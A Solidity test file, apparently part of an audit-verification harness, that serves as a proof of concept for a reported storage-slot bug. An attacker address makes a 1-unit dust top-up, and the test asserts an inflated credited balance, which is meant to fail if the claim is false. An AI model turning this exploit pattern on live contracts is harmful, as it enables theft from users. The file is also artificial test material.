// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9107_L00_r3 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xA11CE);
        _attacker(attacker);
        _victim(address(0xBEEF));
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        // Admin enables the payment token (normal setup).
        blueprint.addPaymentAddress(address(mockToken));

        // Attacker creates a dust entry in the accounting mapping.
        mockToken.mint(attacker, 100e18);
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 1);
        vm.stopPrank();

        // The report claims the entry lives at an unreserved slot that a future
        // upgrade would shift, letting the attacker obtain an inflated credited
        // balance. Assert that harmful outcome; it must fail if the bug is not real.
        uint256 credited = blueprint.userTopUpMp(attacker, address(mockToken));
        assertGt(credited, 1, "userTopUpMp balance not inflated");
    }
}
